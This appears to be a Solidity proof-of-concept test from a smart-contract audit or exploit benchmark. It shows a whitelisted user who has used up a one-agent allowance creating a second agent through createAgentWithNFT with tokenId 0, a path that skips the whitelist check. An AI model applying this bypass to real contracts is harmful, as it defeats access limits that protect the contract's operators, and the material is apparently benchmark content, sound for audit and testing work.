// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L07_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setupState(address attacker) private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        // attacker is a promoted whitelist user (normal setup)
        blueprint.addWhitelistAddress(attacker);
        // attacker owns NFT tokenIds 1 and 0 (dust tokenId)
        nft.mint(attacker, 1);
        nft.mint(attacker, 0);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = makeAddr("attacker");

        _setupState(attacker);

        // Step 1: legitimate single agent creation via whitelist path
        bytes32 proj1 = keccak256("proj1");
        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(
            proj1, "proposal1", dummyAddress, "https://server.example", 1
        );
        vm.stopPrank();

        // whitelist slot is now consumed (Pickup)
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 2, "whitelist not consumed");

        // Step 2: bypass — same whitelisted user creates a SECOND agent via
        // createAgentWithNFT with dust tokenId 0; no whitelist status check there
        bytes32 proj2 = keccak256("proj2");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (proj2, "proposal2", dummyAddress, "https://server.example", 0)
        );
        bool ok = _bypass("whitelistUserCreatesSecondAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: createAgentWithNFT reverted");

        // Assert the forbidden effect: a second deployment request exists for the
        // same user who already used up their one whitelist agent slot
        bytes32 latest = blueprint.getLatestUserProjectID(attacker);
        assertEq(latest, proj2, "second project not created");
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(proj2);
        assertEq(deps.length, 1, "second agent deployment missing");
        assertEq(uint8(blueprint.requestDeploymentStatus(deps[0]).status), 2, "second request not issued");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 2, "whitelist status unchanged (limit bypassed)");
    }
}
